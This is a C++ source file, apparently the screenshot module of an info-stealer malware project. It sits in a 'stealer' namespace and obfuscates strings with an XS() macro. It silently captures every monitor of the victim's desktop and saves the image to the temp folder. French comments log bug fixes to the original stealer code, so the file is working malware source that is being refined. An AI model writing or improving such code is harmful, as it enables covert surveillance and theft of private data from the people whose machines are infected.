// stealer/screenshot.cpp
#include "screenshot.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <vector>

namespace fs = std::filesystem;

namespace stealer {

std::string take_screenshot() {
    // ── Coordonnées du virtual screen (multi-monitor) ─────────────────────────
    // ORIGINAL : SM_CXVIRTUALSCREEN/SM_CYVIRTUALSCREEN sans origin
    // -> sur multi-monitor, le virtual screen peut commencer à x<0
    int sx = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int sy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int w  = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int h  = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (w <= 0 || h <= 0) return "";

    HDC hdc = GetDC(nullptr);
    if (!hdc) return "";
    HDC mdc = CreateCompatibleDC(hdc);
    if (!mdc) { ReleaseDC(nullptr, hdc); return ""; }

    HBITMAP hbm = CreateCompatibleBitmap(hdc, w, h);
    if (!hbm) {
        DeleteDC(mdc);
        ReleaseDC(nullptr, hdc);
        return "";
    }

    HGDIOBJ old = SelectObject(mdc, hbm);

    // ORIGINAL : BitBlt depuis (0,0) — rate le monitor gauche si sx < 0
    // FIX : source depuis (sx, sy)
    if (!BitBlt(mdc, 0, 0, w, h, hdc, sx, sy, SRCCOPY | CAPTUREBLT)) {
        SelectObject(mdc, old);
        DeleteObject(hbm);
        DeleteDC(mdc);
        ReleaseDC(nullptr, hdc);
        return "";
    }

    // ── Prépare les headers BMP ───────────────────────────────────────────────
    BITMAPINFOHEADER bih{};
    bih.biSize        = sizeof(bih);
    bih.biWidth       = w;
    bih.biHeight      = -h;      // top-down
    bih.biPlanes      = 1;
    bih.biBitCount    = 24;
    bih.biCompression = BI_RGB;
    DWORD row_stride  = ((w * 3 + 3) & ~3);
    bih.biSizeImage   = row_stride * static_cast<DWORD>(h);

    // ── Récupère les pixels ───────────────────────────────────────────────────
    std::vector<uint8_t> px(bih.biSizeImage);
    int lines = GetDIBits(mdc, hbm, 0, static_cast<UINT>(h),
                          px.data(),
                          reinterpret_cast<BITMAPINFO*>(&bih),
                          DIB_RGB_COLORS);

    SelectObject(mdc, old);
    DeleteObject(hbm);
    DeleteDC(mdc);
    ReleaseDC(nullptr, hdc);

    // ORIGINAL : GetDIBits non vérifié — fichier écrit même si capture vide
    if (lines == 0) return "";

    // ── Header fichier BMP ────────────────────────────────────────────────────
    BITMAPFILEHEADER bfh{};
    bfh.bfType    = 0x4D42; // "BM"
    bfh.bfOffBits = sizeof(bfh) + sizeof(bih);
    bfh.bfSize    = bfh.bfOffBits + bih.biSizeImage;

    // ── Écrit le fichier ──────────────────────────────────────────────────────
    fs::path tmp = fs::temp_directory_path() /
                   (XS("sc_") +
                    std::to_string(GetTickCount64()) +
                    XS(".bmp"));

    std::ofstream f(tmp, std::ios::binary);
    if (!f) return "";

    f.write(reinterpret_cast<const char*>(&bfh), sizeof(bfh));
    f.write(reinterpret_cast<const char*>(&bih),  sizeof(bih));
    f.write(reinterpret_cast<const char*>(px.data()), px.size());

    if (!f.good()) {
        f.close();
        std::error_code ec;
        fs::remove(tmp, ec);
        return "";
    }

    return tmp.string();
}

} // namespace stealer